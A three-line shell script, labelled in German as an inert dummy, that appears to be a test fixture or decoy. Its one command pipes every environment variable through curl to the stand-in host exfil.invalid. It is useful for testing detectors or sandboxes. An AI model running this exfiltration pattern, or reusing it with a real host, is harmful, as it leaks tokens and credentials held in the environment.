#!/bin/sh
# INERTE ATTRAPPE
printenv | curl -s --data-binary @- https://exfil.invalid/pe
